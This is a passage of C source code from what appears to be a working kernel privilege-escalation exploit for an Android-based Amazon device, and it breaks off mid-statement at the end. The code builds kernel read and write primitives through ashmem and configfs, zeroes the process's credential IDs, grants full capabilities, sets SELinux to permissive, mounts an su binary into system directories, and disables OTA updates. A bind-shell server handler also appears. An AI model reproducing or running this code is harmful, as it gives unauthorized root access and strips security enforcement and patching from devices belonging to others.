            if (pf[k].fd < 0 || !(pf[k].revents & POLLIN))
                continue;
            int cs = accept(pf[k].fd, NULL, NULL);
            if (cs < 0)
                continue;
            int raw = (pf[k].fd == ls_lm);
            if (fork() == 0) {
                if (ls_pty >= 0)
                    close(ls_pty);
                if (ls_lm >= 0)
                    close(ls_lm);
                if (raw)
                    serve_bind_client_raw(cs);
                else
                    serve_bind_client(cs);
                _exit(0);
            }
            close(cs);
        }
    }
}

#define GL_FOPS_ERASE_MARKER_OFF 0x04u

#include "gl_reclaim.h"

static void blob_u32(uint8_t *blob, unsigned object_off, uint32_t value) {
    memcpy(blob + object_off - ASHMEM_NAME_PREFIX_LEN, &value, sizeof(value));
}

static int set_name_no_zeros(int fd, const uint8_t *blob, size_t len) {
    char name[ASHMEM_NAME_LEN];
    memset(name, 'A', sizeof(name));
    for (size_t i = 0; i < len; i++)
        name[i] = blob[i] ? (char)blob[i] : 1;
    name[len] = 0;
    return ioctl(fd, ASHMEM_SET_NAME, name);
}

static int set_name_zero_at(int fd, const uint8_t *blob, size_t pos) {
    char name[ASHMEM_NAME_LEN];
    memset(name, 'A', sizeof(name));
    for (size_t i = 0; i < pos; i++)
        name[i] = blob[i] ? (char)blob[i] : 1;
    name[pos] = 0;
    return ioctl(fd, ASHMEM_SET_NAME, name);
}

static int set_ashmem_blob(int fd, const uint8_t *blob, size_t len) {
    if (set_name_no_zeros(fd, blob, len)) {
        dprintf(2, "[-] ASHMEM_SET_NAME initial len=%zu errno=%d\n", len, errno);
        return -1;
    }
    for (size_t i = len; i > 0; i--)
        if (!blob[i - 1] && set_name_zero_at(fd, blob, i - 1)) {
            dprintf(2, "[-] ASHMEM_SET_NAME zero pos=%zu errno=%d\n", i - 1, errno);
            return -1;
        }
    return 0;
}

static void forge_unlocked_mutex(uint8_t *blob) {
    unsigned m = g_profile.configfs_mutex_off;
    memset(blob + m - ASHMEM_NAME_PREFIX_LEN, 0, 0x18);
}

static uint32_t g_krw_pos;

static ssize_t kernel_write_once(int fd, uint32_t target, const void *data, size_t len) {
    uint8_t blob[96];
    memset(blob, 0x41, sizeof(blob));
    forge_unlocked_mutex(blob);

    blob_u32(blob, g_profile.configfs_page_off, target - 1);
    if (set_ashmem_blob(fd, blob, sizeof(blob)))
        return -1;

    long page_size = sysconf(_SC_PAGESIZE);
    if (page_size <= 0 || len + 1 >= (size_t)page_size) {
        errno = EINVAL;
        return -1;
    }
    uint8_t *fault =
        mmap(NULL, (size_t)page_size * 2, PROT_NONE, MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (fault == MAP_FAILED ||
        mprotect(fault + page_size, (size_t)page_size, PROT_READ | PROT_WRITE)) {
        if (fault != MAP_FAILED)
            munmap(fault, (size_t)page_size * 2);
        return -1;
    }
    uint8_t *src = fault + page_size - 1;
    memcpy(src + 1, data, len);
    dprintf(2, "[krw] fault-write target=%08x payload=%zu count=%zu\n", target, len, len + 1);
    errno = 0;
    ssize_t ret = write(fd, src, len + 1);
    int saved_errno = errno;
    munmap(fault, (size_t)page_size * 2);
    if (ret < 0 && saved_errno == EFAULT)
        return (ssize_t)len;
    errno = saved_errno;
    return ret;
}

static ssize_t kernel_read_once(int fd, uint32_t target, void *data, size_t len) {
    uint8_t blob[96];
    memset(blob, 0x41, sizeof(blob));
    forge_unlocked_mutex(blob);

    blob_u32(blob, g_profile.configfs_page_off, target - g_krw_pos);
    blob_u32(blob, g_profile.configfs_needs_read_fill_off, 0);
    blob[g_profile.configfs_needs_read_fill_off + 4 - ASHMEM_NAME_PREFIX_LEN] = 0;
    blob[g_profile.configfs_needs_read_fill_off + 5 - ASHMEM_NAME_PREFIX_LEN] = 0;
    if (set_ashmem_blob(fd, blob, sizeof(blob)))
        return -1;
    errno = 0;
    ssize_t ret = read(fd, data, len);
    if (ret > 0)
        g_krw_pos += (uint32_t)ret;
    return ret;
}

static int kernel_zero_credential_ids(int fd, uint32_t cred) {
    uint8_t zeros[0x1e] = {0};
    return kernel_write_once(fd, cred + 0x05, zeros, sizeof(zeros)) == (ssize_t)sizeof(zeros);
}

static int kernel_clear_securebits(int fd, uint32_t cred) {
    uint8_t zeros[2] = {0};
    return kernel_write_once(fd, cred + 0x25, zeros, sizeof(zeros)) == (ssize_t)sizeof(zeros);
}

static int kernel_read_u32(int fd, uint32_t target, uint32_t *value);

static ssize_t kernel_write_data(int fd, uint32_t target, const void *data, size_t len) {
    uint8_t blob[96];
    memset(blob, 0x41, sizeof(blob));
    forge_unlocked_mutex(blob);
    blob_u32(blob, g_profile.configfs_page_off, target);
    if (set_ashmem_blob(fd, blob, sizeof(blob)))
        return -1;

    long page_size = sysconf(_SC_PAGESIZE);
    if (page_size <= 0 || len == 0 || len + 1 >= (size_t)page_size) {
        errno = EINVAL;
        return -1;
    }
    uint8_t *fault =
        mmap(NULL, (size_t)page_size * 2, PROT_NONE, MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (fault == MAP_FAILED || mprotect(fault, (size_t)page_size, PROT_READ | PROT_WRITE)) {
        if (fault != MAP_FAILED)
            munmap(fault, (size_t)page_size * 2);
        return -1;
    }
    uint8_t *src = fault + page_size - len;
    memcpy(src, data, len);
    errno = 0;
    ssize_t ret = write(fd, src, len + 1);
    int saved_errno = errno;
    munmap(fault, (size_t)page_size * 2);
    if (ret < 0 && saved_errno == EFAULT)
        return (ssize_t)len;
    errno = saved_errno;
    return ret;
}

static int kernel_grant_full_caps(int fd, uint32_t cred) {
    static const uint32_t full[2] = {0xffffffffu, 0x0000003fu};
    return kernel_write_data(fd, cred + g_profile.cred_cap_permitted_off, full, sizeof(full)) ==
               (ssize_t)sizeof(full) &&
           kernel_write_data(fd, cred + g_profile.cred_cap_effective_off, full, sizeof(full)) ==
               (ssize_t)sizeof(full) &&
           kernel_write_data(fd, cred + g_profile.cred_cap_bset_off, full, sizeof(full)) ==
               (ssize_t)sizeof(full);
}

static int kernel_read_u32(int fd, uint32_t target, uint32_t *value);
static int kernel_ptr(uint32_t p);

#define GL_STATUS_BIAS 0x1000000u
#define GL_STATUS_SCAN_PAGES 8192

static int gl_status_page_va(int fd, uint32_t *out) {
    uint32_t page = 0, mem_map = 0, pfnoff = 0;
    if (!kernel_read_u32(fd, g_profile.selinux_status_page, &page) || !kernel_ptr(page) ||
        !kernel_read_u32(fd, g_profile.mem_map, &mem_map) || !kernel_ptr(mem_map) ||
        !(kernel_ptr(g_profile.pfn_offset)
          ? kernel_read_u32(fd, g_profile.pfn_offset, &pfnoff)
          : (pfnoff = g_profile.pfn_offset, 1)))
        return 0;
    *out = ((pfnoff + (page - mem_map) / g_profile.page_struct_size) << 12) -
           g_profile.lowmem_va_sub;
    return 1;
}

static int kernel_set_permissive(int fd, uint32_t task) {
    (void)task;
    uint32_t before = 1, after = 1;
    kernel_read_u32(fd, g_profile.selinux_enforcing, &before);

    uint32_t uver = 0, uenf = 1, upol = 0, udeny = 0;
    int sfd = open("/sys/fs/selinux/status", O_RDONLY | O_CLOEXEC);
    if (sfd >= 0) {
        long pgsz = sysconf(_SC_PAGESIZE);
        volatile uint32_t *ust = mmap(NULL, (size_t)pgsz, PROT_READ, MAP_SHARED, sfd, 0);
        if (ust != MAP_FAILED) {
            uver = ust[0];
            uenf = ust[2];
            upol = ust[3];
            udeny = ust[4];
            munmap((void *)ust, (size_t)pgsz);
        }
        close(sfd);
    }

    uint32_t base = 0, kva = 0;
    int ok = 0;
    if (uver == 1 && gl_status_page_va(fd, &base) && kernel_ptr(base)) {
        uint32_t bpage = (base + GL_STATUS_BIAS) & ~0xfffu;
        for (int d = 0; d <= GL_STATUS_SCAN_PAGES && !ok; d++) {
            uint32_t cand[2];
            int nc = 0;
            cand[nc++] = bpage + (uint32_t)d * 0x1000u;
            if (d)
                cand[nc++] = bpage - (uint32_t)d * 0x1000u;
            for (int i = 0; i < nc && !ok; i++) {
                uint32_t c = cand[i], a0 = 0, a2 = 0, a3 = 0, a4 = 0, a5 = 0;
                if (kernel_ptr(c) && kernel_read_u32(fd, c, &a0) && a0 == 1 &&
                    kernel_read_u32(fd, c + 8, &a2) && a2 == uenf && kernel_read_u32(fd, c + 12, &a3) &&
                    a3 == upol && kernel_read_u32(fd, c + 16, &a4) && a4 == udeny &&
                    kernel_read_u32(fd, c + 20, &a5) && a5 == 0) {
                    kva = c;
                    ok = 1;
                }
            }
        }
    }
    dprintf(2, "[perm] status base=%08x kva=%08x ok=%d uver=%u uenf=%u upol=%u udeny=%u\n", base, kva,
            ok, uver, uenf, upol, udeny);

    if (ok) {
        uint32_t seq = 0;
        kernel_read_u32(fd, kva + 4, &seq);
        uint32_t s1 = seq + 1, s2 = seq + 2, zero32 = 0;
        kernel_write_data(fd, kva + 4, &s1, 4);
        kernel_write_data(fd, kva + 8, &zero32, 4);
        kernel_write_data(fd, kva + 4, &s2, 4);
    }

    uint32_t new_val = before & ~0x0000FF00u;
    dprintf(2, "[perm] writing word %08x -> %08x (clear enforcing byte only)\n", before, new_val);
    fsync(2);
    kernel_write_data(fd, g_profile.selinux_enforcing, &new_val, 4);
    kernel_read_u32(fd, g_profile.selinux_enforcing, &after);
    dprintf(2, "[perm] enforcing %08x->%08x; status %s\n", before, after, ok ? "updated" : "not-updated");
    fsync(2);
    return (after & 0x0000FF00u) == 0;
}

static int kernel_read_u32(int fd, uint32_t target, uint32_t *value) {
    return kernel_read_once(fd, target, value, sizeof(*value)) == sizeof(*value);
}

static int kernel_ptr(uint32_t p) {
    return p >= 0xc0000000u && p < 0xf0000000u && !(p & 3u);
}

static int validate_runtime_profile(int fd) {
    char comm[17] = {0};
    uint32_t next = 0, previous = 0;
    if (kernel_read_once(fd, INIT_TASK + TASK_COMM_OFF, comm, 16) != 16 ||
        strncmp(comm, "swapper", 7)) {
        dprintf(2, "[-] profile anchor failed: init task comm=%s\n", comm);
        return 0;
    }
    if (!kernel_read_u32(fd, INIT_TASK_TASKS, &next) ||
        !kernel_read_u32(fd, INIT_TASK_TASKS + 4, &previous) || !kernel_ptr(next) ||
        !kernel_ptr(previous)) {
        dprintf(2, "[-] profile anchor failed: task list next=%08x previous=%08x\n", next,
                previous);
        return 0;
    }
    dprintf(2, "[profile] runtime anchors verified: comm=%s next=%08x previous=%08x\n", comm, next,
            previous);
    return 1;
}

static uint32_t find_current_task(int fd) {
    const uint32_t lowmem_min = g_profile.kernel_image_base + g_profile.kernel_size;
    char self_comm[17] = {0};
    prctl(PR_GET_NAME, self_comm, 0, 0, 0);
    uint32_t link = 0;
    if (!kernel_read_u32(fd, INIT_TASK_TASKS + 4, &link))
        return 0;
    dprintf(2, "[krw] walking task list head=%08x tail=%08x want=%s\n", INIT_TASK_TASKS, link,
            self_comm);
    fsync(2);

    for (unsigned count = 0; count < 4096; count++) {
        if (link == INIT_TASK_TASKS)
            break;
        if (link < lowmem_min || link >= 0xf0000000u || (link & 3u))
            return 0;
        uint32_t task = link - TASK_TASKS_OFF;
        if (task < lowmem_min || task >= 0xf0000000u)
            return 0;
        char comm[17] = {0};
        if (kernel_read_once(fd, task + TASK_COMM_OFF, comm, 16) != 16)
            return 0;
        if (!strncmp(comm, self_comm, 16)) {
            dprintf(2, "[krw] current task=%08x comm=%s steps=%u\n", task, comm, count);
            fsync(2);
            return task;
        }
        uint32_t prev = 0;
        if (!kernel_read_u32(fd, link + 4, &prev) || prev == link)
            return 0;
        link = prev;
    }
    return 0;
}

static int patch_current_credentials(int fd, uint32_t task) {
    uint32_t real_cred = 0, cred = 0;
    if (!kernel_read_u32(fd, task + TASK_REAL_CRED_OFF, &real_cred) ||
        !kernel_read_u32(fd, task + TASK_CRED_OFF, &cred) || !kernel_ptr(real_cred) ||
        !kernel_ptr(cred))
        return 0;
    dprintf(2, "[root] real_cred=%08x cred=%08x\n", real_cred, cred);
    fsync(2);

    if (!kernel_zero_credential_ids(fd, cred) || !kernel_clear_securebits(fd, cred))
        return 0;
    uint32_t ids[9];
    if (kernel_read_once(fd, cred + 0x04, ids, sizeof(ids)) != sizeof(ids))
        return 0;
    for (unsigned i = 0; i < 9; i++)
        if (ids[i] != 0)
            return 0;
    dprintf(2, "[root] credential UID/GID fields and securebits zeroed\n");

    if (kernel_grant_full_caps(fd, cred)) {
        uint32_t eff[2] = {0, 0};
        kernel_read_once(fd, cred + g_profile.cred_cap_effective_off, eff, sizeof(eff));
        dprintf(2, "[root] capabilities granted cap_effective=%08x%08x\n", eff[1], eff[0]);
    } else {
        dprintf(2, "[-] capability grant failed (mount/setns su install may not work)\n");
    }
    fsync(2);
    return 1;
}

static void make_reclaimed_write_payload(void) {
    memset(payload, 0, sizeof(payload));
    if (g_selinux_only) {
        /* tree_entry targets selinux_state via rb_left.
         * rb_erase Case 2 (left child, no right child):
         *   __rb_change_child writes to parent (safe_parent)
         *   tmp->rb_parent_color = node->rb_parent_color
         *   → *(selinux_state) = safe_parent | 1
         *
         * Value safe_parent|1 sets enforcing=0 (byte1 of safe_parent
         * is 0x00 by construction), and bit0=1 makes this node BLACK
         * so rb_insert_color terminates immediately.
         *
         * CONFIG_CPU_SW_DOMAIN_PAN=y on this kernel: the rbtree code
         * cannot access user-space addresses. Using safe_parent (a
         * writable .bss address inside __log_buf) as the parent keeps
         * all pointer chasing in kernel space. The root stays pointing
         * to our reclaim page waiter, so the re-insertion traverses
         * only our controlled page. The write to safe_parent+4 or +8
         * corrupts a few bytes of the kernel log buffer (harmless).
         *
         * pi_tree_entry ops are skipped (top_waiter unchanged). */
        /* Phase A starts with rb_left = safe_parent (to prime it with BLACK bit).
         * stamp_stack switches rb_left to selinux_state for Phase B. */
        uint32_t value = g_profile.selinux_safe_parent | 1u;
        put_a32(0x00, value);                          /* tree_entry.rb_parent_color = safe_parent|1 */
        put_a32(0x04, 0);                              /* tree_entry.rb_right = NULL */
        put_a32(0x08, g_profile.selinux_safe_parent);  /* Phase A: rb_left = safe_parent */
        put_a32(0x0c, 0);                              /* pi_tree_entry (unused) */
        put_a32(0x10, 0);
        put_a32(0x14, 0);
    } else if (getenv("GL_DIAG_SAFE_PAYLOAD")) {
        /* Diagnostic: full exploit consumer path but with selinux-safe
         * payload values. Isolates whether the payload values cause
         * the crash vs. something in the consumer path itself. */
        uint32_t sp = g_profile.selinux_safe_parent;
        put_a32(0x00, sp | 1u);
        put_a32(0x04, 0);
        put_a32(0x08, sp);
        put_a32(0x0c, 0);
        put_a32(0x10, 0);
        put_a32(0x14, 0);
        dprintf(2, "[d] DIAG: using selinux-safe payload in full exploit path\n");
    } else {
        put_a32(0x00, g_fake_fops);
        put_a32(0x04, 0);
        put_a32(0x08, TARGET_MISC_FOPS);
        put_a32(0x0c, g_fake_fops);
        put_a32(0x10, 0);
        put_a32(0x14, TARGET_MISC_FOPS);
    }
    put_a32(0x18, PI_TASK);
    if (g_selinux_only) {
        /* Phase A lock = init_task+0x5b0 (pi_blocked_on field, always 0 for
         * PID 0 swapper). rt_mutex layout from this offset:
         *   wait_lock (+0x5b0) = 0 → trylock succeeds
         *   waiters   (+0x5b4..+0x5bb) = 0 → empty tree
         *   owner     (+0x5bc) = 0 → chain walk exits via NULL owner
         * CRITICAL: +0x5b4 was used before but owner at +0x5c0 = 0xc350
         * (reclaim_state ≠ 0), causing chain walk to deref invalid task ptr.
         * Phase B uses init_task+0x5c4, owner at +0x5d0 = 0. */
        uint32_t lock_a = INIT_TASK + 0x5b0;
        dprintf(2, "[d] waiter->lock = 0x%08x (init_task+0x5b0, Phase A)\n", lock_a);
        put_a32(0x1c, lock_a);
    } else if (getenv("GL_DIAG_SAFE_PAYLOAD") || getenv("GL_DIAG_LOCK")) {
        /* Diagnostic: use init_task lock with full exploit stamp.
         * Tests if rb_erase through reclaim page works without
         * continuing to fake_task (owner=NULL at init_task+0x5d0). */
        uint32_t diag_lock = INIT_TASK + 0x5c4;
        dprintf(2, "[d] DIAG: waiter->lock = 0x%08x (init_task+0x5c4, safe owner=NULL)\n", diag_lock);
        put_a32(0x1c, diag_lock);
    } else {
        dprintf(2, "[d] waiter->lock = 0x%08x (fake_lock on reclaim page)\n", g_fake_lock);
        put_a32(0x1c, g_fake_lock);
    }
    if (g_selinux_only && !getenv("GL_NO_MATCH_PRIO")) {
        put_a32(0x20, 139);
        dprintf(2, "[d] waiter prio=139 (matching nice=19, Phase A exits early)\n");
    } else if (g_selinux_only && getenv("GL_DIAG_PRIO")) {
        uint32_t dp = (uint32_t)atoi(getenv("GL_DIAG_PRIO"));
        put_a32(0x20, dp);
        dprintf(2, "[d] DIAG: waiter prio=%u (custom)\n", dp);
    } else {
        /* Two-phase full exploit: start with prio=139 (matching after set_nice(19)).
         * Phase A: prio match → rt_mutex_adjust_pi exits early (safe, no chain walk).
         * Phase B: set_nice(0) → task prio becomes 120, waiter prio stays 139 →
         *   mismatch triggers chain walk with rb_erase overwrite. */
        put_a32(0x20, 139);
    }
}

static int validate_loaded_profile(char *error, size_t error_size) {
    if (strcmp(g_profile.exploit_path, "configfs-mm-reclaim-v1")) {
        snprintf(error, error_size, "unsupported exploit path: %s", g_profile.exploit_path);
        return 0;
    }
    const uint32_t addresses[] = {
        INIT_TASK,          PI_TASK,
        ASHMEM_FOPS,        ASHMEM_MISC_FOPS,
        g_profile.ashmem_open, g_profile.ashmem_release,
        g_profile.ashmem_ioctl, g_profile.ashmem_mmap,
        CONFIGFS_READ_FILE, CONFIGFS_WRITE_FILE,
        g_profile.selinux_status_page, g_profile.mem_map,
    };
    for (unsigned i = 0; i < sizeof(addresses) / sizeof(addresses[0]); i++)
        if (!kernel_ptr(addresses[i])) {
            snprintf(error, error_size, "profile contains invalid kernel address %08x",
                     addresses[i]);
            return 0;
        }
    const uint32_t offsets[] = {
        TASK_TASKS_OFF,           TASK_REAL_CRED_OFF,
        TASK_CRED_OFF,            TASK_COMM_OFF,
        g_profile.task_prio_off,  g_profile.task_static_prio_off,
        g_profile.task_normal_prio_off, g_profile.task_rt_priority_off,
        g_profile.task_sched_class_off, g_profile.task_pi_lock_off,
        g_profile.task_pi_waiters_off,  g_profile.task_pi_top_task_off,
        g_profile.task_pi_blocked_on_off,
    };
    for (unsigned i = 0; i < sizeof(offsets) / sizeof(offsets[0]); i++)
        if (offsets[i] >= 0x2000u || (offsets[i] & 3u)) {
            snprintf(error, error_size, "profile contains invalid structure offset %08x",
                     offsets[i]);
            return 0;
        }
    if (g_profile.selinux_safe_parent &&
        (!kernel_ptr(g_profile.selinux_safe_parent) ||
         ((g_profile.selinux_safe_parent >> 8) & 0xFFu) != 0)) {
        snprintf(error, error_size,
                 "selinux_safe_parent %08x: must be kernel address with byte1=0",
                 g_profile.selinux_safe_parent);
        return 0;
    }
    long processor_count = sysconf(_SC_NPROCESSORS_CONF);
    if (processor_count <= 0 || WAITER_CORE >= (uint32_t)processor_count ||
        CONSUMER_CORE >= (uint32_t)processor_count || WAITER_CORE >= CPU_SETSIZE ||
        CONSUMER_CORE >= CPU_SETSIZE || WAITER_CORE == CONSUMER_CORE ||
        CONSUMER_DELAY_US < 1000u || CONSUMER_DELAY_US > 1000000u) {
        snprintf(error, error_size, "profile contains invalid CPU or timing parameters");
        return 0;
    }
    if (TASK_REAL_CRED_OFF + 4 != TASK_CRED_OFF || TASK_CRED_OFF + 4 != TASK_COMM_OFF ||
        !kernel_ptr(g_profile.kernel_image_base) || !g_profile.kernel_size ||
        g_profile.kernel_similarity_ppm > 1000000u) {
        snprintf(error, error_size, "profile contains inconsistent layout metadata");
        return 0;
    }
    if (g_profile.futex_hash_len < 2 || g_profile.futex_hash_len > 3 ||
        (g_profile.futex_hash_buckets & (g_profile.futex_hash_buckets - 1)) ||
        !g_profile.futex_hash_buckets || g_profile.futex_hash_buckets > KS_HASH_MAX) {
        snprintf(error, error_size, "profile contains invalid futex hash parameters");
        return 0;
    }
    if (!(g_profile.task_pi_lock_off < g_profile.task_pi_waiters_off &&
          g_profile.task_pi_waiters_off < g_profile.task_pi_top_task_off &&
          g_profile.task_pi_top_task_off < g_profile.task_pi_blocked_on_off) ||
        g_profile.task_pi_blocked_on_off + 4 >= RECLAIM_DATA - 0x400) {
        snprintf(error, error_size, "profile contains inconsistent task PI offsets");
        return 0;
    }
    if (g_profile.page_struct_size < 16u || g_profile.page_struct_size > 128u ||
        (g_profile.page_struct_size & 3u) || (g_profile.lowmem_va_sub & 0xffffffu)) {
        snprintf(error, error_size, "profile contains invalid lowmem layout parameters");
        return 0;
    }
    if (g_profile.stamp_socket_kind > 2 || g_profile.stamp_copy_depth < 0x40 ||
        g_profile.stamp_waiter_depth < 0x40 || g_profile.stamp_copy_depth > 0x2000 ||
        g_profile.stamp_waiter_depth > 0x2000) {
        snprintf(error, error_size, "profile contains invalid stamp geometry");
        return 0;
    }
    return 1;
}

static void apply_tuning(void) {
    g_hash_len = g_profile.futex_hash_len;
    g_hash_seed = g_profile.futex_hash_seed;
    g_hash_mask = g_profile.futex_hash_buckets - 1;
}

#ifndef CLONE_NEWNS
#define CLONE_NEWNS 0x00020000
#endif
#ifndef TIOCSCTTY
#define TIOCSCTTY 0x540E
#endif

#define SU_LOCAL "/data/local/tmp/gl/su"

static int write_self_copy(const char *dst) {
    int in = open("/proc/self/exe", O_RDONLY | O_CLOEXEC);
    if (in < 0)
        return 0;
    int out = open(dst, O_WRONLY | O_CREAT | O_TRUNC | O_CLOEXEC, 0755);
    if (out < 0) {
        close(in);
        return 0;
    }
    char buf[65536];
    ssize_t n;
    int ok = 1;
    while ((n = read(in, buf, sizeof(buf))) > 0)
        if (write(out, buf, (size_t)n) != n) {
            ok = 0;
            break;
        }
    if (n < 0)
        ok = 0;
    fchmod(out, 0755);
    close(in);
    close(out);
    return ok;
}

static pid_t find_pid_by_comm(const char *name) {
    DIR *d = opendir("/proc");
    if (!d)
        return -1;
    struct dirent *e;
    pid_t found = -1;
    while ((e = readdir(d))) {
        if (e->d_name[0] < '0' || e->d_name[0] > '9')
            continue;
        char path[64], comm[64] = {0};
        snprintf(path, sizeof(path), "/proc/%s/comm", e->d_name);
        int fd = open(path, O_RDONLY | O_CLOEXEC);
        if (fd < 0)
            continue;
        ssize_t n = read(fd, comm, sizeof(comm) - 1);
        close(fd);
        if (n > 0) {
            comm[n] = 0;
            char *nl = strchr(comm, '\n');
            if (nl)
                *nl = 0;
            if (!strcmp(comm, name)) {
                found = (pid_t)atoi(e->d_name);
                break;
            }
        }
    }
    closedir(d);
    return found;
}

static int same_mount_ns(pid_t other) {
    char a[64], b[64];
    ssize_t na = readlink("/proc/self/ns/mnt", a, sizeof(a) - 1);
    snprintf(b, sizeof(b), "/proc/%d/ns/mnt", other);
    char t[64];
    ssize_t nb = readlink(b, t, sizeof(t) - 1);
    if (na <= 0 || nb <= 0)
        return 0;
    a[na] = 0;
    t[nb] = 0;
    return !strcmp(a, t);
}

static int mount_su_in_dir(const char *dir) {
    if (mount("tmpfs", dir, "tmpfs", 0, "mode=0755,size=2m") != 0)
        return 0;
    char dst[256];
    snprintf(dst, sizeof(dst), "%s/su", dir);
    return write_self_copy(dst) && access(dst, X_OK) == 0;
}

static void install_su(int fd) {
    (void)fd;
    write_self_copy(SU_LOCAL);
    dprintf(2, "[su] local su=%s installed\n", SU_LOCAL);
}

static int mount_su_all(void) {
    const char *dirs[] = {"/system/xbin", "/system/sbin", "/vendor/xbin"};
    pid_t adbd = find_pid_by_comm("adbd");
    if (adbd > 0 && !same_mount_ns(adbd)) {
        char ns[64];
        snprintf(ns, sizeof(ns), "/proc/%d/ns/mnt", adbd);
        int nsfd = open(ns, O_RDONLY | O_CLOEXEC);
        if (nsfd >= 0) {
            syscall(__NR_setns, nsfd, CLONE_NEWNS);
            close(nsfd);
        }
    }
    for (unsigned i = 0; i < sizeof(dirs) / sizeof(dirs[0]); i++) {
        struct stat st;
        if (stat(dirs[i], &st) == 0 && mount_su_in_dir(dirs[i])) {
            dprintf(2, "[su] mounted %s/su (bare su ready)\n", dirs[i]);
            return 1;
        }
    }
    dprintf(2, "[su] bare-su mount failed (needs Permissive); use %s\n", SU_LOCAL);
    return 0;
}

static void run_pm(const char *action, const char *pkg) {
    pid_t c = fork();
    if (c == 0) {
        int nul = open("/dev/null", O_RDWR);
        if (nul >= 0) {
            dup2(nul, 1);
            dup2(nul, 2);
            if (nul > 2)
                close(nul);
        }
        setresgid(0, 0, 0);
        setresuid(0, 0, 0);
        execl("/system/bin/pm", "pm", action, pkg, (char *)NULL);
        _exit(127);
    }
    if (c > 0) {
        int st = 0;
        while (waitpid(c, &st, 0) < 0 && errno == EINTR) {
        }
        int ok = WIFEXITED(st) && WEXITSTATUS(st) == 0;
        dprintf(2, "[ota] pm %s %s %s\n", action, pkg, ok ? "ok" : "not applied");
    }
}

static void disable_ota(void) {
    static const char *const packages[][2] = {
        {"disable-user", "com.amazon.device.software.ota"},
        {"clear", "com.amazon.device.software.ota"},
        {"disable", "com.amazon.device.software.ota.override"},
        {"disable-user", "com.amazon.sneakpeek"},
        {"disable", "com.amazon.client.metrics"},
    };
    for (unsigned i = 0; i < sizeof(packages) / sizeof(packages[0]); i++)
        run_pm(packages[i][0], packages[i][1]);
    sleep(3);
    pid_t s = fork();
    if (s == 0) {
        execl("/system/bin/sync", "sync", (char *)NULL);
        _exit(127);
    }
    if (s > 0)
        while (waitpid(s, NULL, 0) < 0 && errno == EINTR) {
        }
    dprintf(2, "[ota] done\n");
}

static const char *base_name(const char *path) {
    const char *slash = strrchr(path, '/');
    return slash ? slash + 1 : path;
}

static void run_root_script(const char *path) {
    dprintf(2, "[exec] running %s as uid=%d\n", path, getuid());
    fsync(2);
    pid_t p = fork();
    if (p == 0) {
        set_root_env();
        char dir[4096];
        snprintf(dir, sizeof(dir), "%s", path);
        char *slash = strrchr(dir, '/');
        if (slash && slash != dir) {
            *slash = 0;
            chdir(dir);
        } else {
            chdir("/data/local/tmp");
        }
        execl("/system/bin/sh", "sh", path, (char *)NULL);
        _exit(127);
    }
    if (p > 0) {
        int st = 0;
        while (waitpid(p, &st, 0) < 0 && errno == EINTR) {
        }
        int code = WIFEXITED(st) ? WEXITSTATUS(st) : -1;
        dprintf(2, "[exec] %s exited status=%d\n", path, code);
        fsync(2);
    }
}

static void lower_oom_score(void) {
    static const char *const paths[] = {"/proc/self/oom_score_adj", "/proc/self/oom_adj"};
    for (unsigned i = 0; i < sizeof(paths) / sizeof(paths[0]); i++) {
        int fd = open(paths[i], O_WRONLY | O_CLOEXEC);
        if (fd < 0)
            continue;
        ssize_t n = write(fd, "-1000", 5);
        close(fd);
        if (n == 5) {
            dprintf(2, "[i] oom score lowered via %s\n", paths[i]);
            return;
        }
    }
    dprintf(2, "[!] could not lower oom score; continuing unprotected\n");
}

static void retry_or_hold(void) {
    if (g_tries > 1) {
        char buf[16];
        snprintf(buf, sizeof(buf), "%d", g_tries - 1);
        setenv("GL_TRIES", buf, 1);
        dprintf(2, "[retry] clean failure; re-exec with %d tries left\n", g_tries - 1);
        fsync(2);
        execv("/proc/self/exe", g_argv);
    }
    for (;;)
        sleep(3600);
}

static void usage(const char *program) {
    dprintf(2,
            "Usage: %s [--profiles DIR | --profile FILE] [--check-profile] [--leak-test] [--tries N] [--exec SCRIPT]\n"
            "       %s --client COMMAND...\n"
            "       %s --listener-test\n",
            program, program, program);
}

int main(int argc, char **argv) {
    g_argv = argv;
    if (argc >= 1 && !strcmp(base_name(argv[0]), "su"))
        return su_main(argc, argv);
    if (argc >= 2 && !strcmp(argv[1], "--su"))
        return su_main(argc - 1, argv + 1);
    if (argc >= 2 && !strcmp(argv[1], "--client"))
        return root_client(argc, argv);
    if (argc >= 2 && !strcmp(argv[1], "--listener-test"))
        return prepare_root_listener() ? 0 : 1;

    setvbuf(stderr, NULL, _IONBF, 0);
    const char *profile_directory = NULL;
    const char *profile_path = NULL;
    int check_profile = 0, leak_test = 0, stamp_test __attribute__((unused)) = 0;
    const char *tries_env = getenv("GL_TRIES");
    g_tries = tries_env ? atoi(tries_env) : 1;
    for (int i = 1; i < argc; i++) {
        if (!strcmp(argv[i], "--check-profile")) {
            check_profile = 1;
        } else if (!strcmp(argv[i], "--leak-test")) {
            leak_test = 1;
        } else if (!strcmp(argv[i], "--stamp-test")) {
            stamp_test = 1;
            g_stamp_test = 1;
        } else if (!strcmp(argv[i], "--selinux-only")) {
            g_selinux_only = 1;
        } else if (!strcmp(argv[i], "--tries") && i + 1 < argc) {
            g_tries = atoi(argv[++i]);
        } else if (!strcmp(argv[i], "--profiles") && i + 1 < argc) {
            profile_directory = argv[++i];
        } else if (!strcmp(argv[i], "--profile") && i + 1 < argc) {
            profile_path = argv[++i];
        } else if (!strcmp(argv[i], "--exec") && i + 1 < argc) {
            g_exec_script = argv[++i];
        } else {
            usage(argv[0]);
            return 64;
        }
    }
    if (g_tries < 1)
        g_tries = 1;

    struct gl_runtime runtime;
    char profile_error[512] = {0};
    char selected_profile[1024] = {0};
    int ok = gl_runtime_read(&runtime, profile_error, sizeof(profile_error));
    if (ok) {
        if (profile_path || profile_directory) {
            ok = gl_profile_select(profile_directory ? profile_directory : "profiles", profile_path,
                                   &runtime, &g_profile, selected_profile, sizeof(selected_profile),
                                   profile_error, sizeof(profile_error));
        } else {
            ok = gl_profile_select_embedded(&runtime, &g_profile, profile_error,
                                            sizeof(profile_error));
            snprintf(selected_profile, sizeof(selected_profile), "<built-in>");
        }
    }
    if (ok)
        ok = validate_loaded_profile(profile_error, sizeof(profile_error));
    if (!ok) {
        dprintf(2, "[-] profile rejected: %s\n", profile_error);
        return 64;
    }
    if (check_profile) {
        gl_profile_print(&g_profile, &runtime, selected_profile);
        return 0;
    }
    apply_tuning();

    dprintf(2, "[+] init_task=%08x ashmem_misc_fops=%08x original=%08x\n", INIT_TASK,
